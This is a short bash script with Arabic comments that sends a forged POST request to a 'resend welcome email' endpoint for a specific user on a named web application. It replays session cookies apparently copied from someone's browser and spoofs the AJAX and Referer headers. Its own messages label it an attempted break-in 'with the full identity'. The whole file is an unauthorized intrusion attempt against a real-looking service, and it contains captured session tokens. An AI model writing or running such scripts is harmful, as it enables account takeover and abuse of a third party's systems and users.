#!/bin/bash

URL="https://app.orgmeter.com/company/ajax/user/resend-welcome-email/31891"

# تجميع شامل لكل الكوكيز التي ظهرت في الشاشة عندك
COOKIE="AWSALB=4zdxp9H31V+81E/HifkkB8hCMc/oyZxs1Wi/IgsNuNWi3URsO+/Nl3zXWmHYbfymuIzzmPZuaqBvTKF+eza0xHvTk6o1mkYZ4fxpdEN9wOBx9Mu6djIyL3QKfJbE; AWSALBCORS=4zdxp9H31V+81E/HifkkB8hCMc/oyZxs1Wi/IgsNuNWi3URsO+/Nl3zXWmHYbfymuIzzmPZuaqBvTKF+eza0xHvTk6o1mkYZ4fxpdEN9wOBx9Mu6djIyL3QKfJbE"

echo "[*] محاولة الاختراق بالهوية الكاملة..."

curl -i -X POST "$URL" \
     -H "Cookie: $COOKIE" \
     -H "X-Requested-With: XMLHttpRequest" \
     -H "Referer: https://app.orgmeter.com/company/users" \
     -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36" \
     -d ""

echo -e "\n\n[*] فحص النتيجة النهائية..."
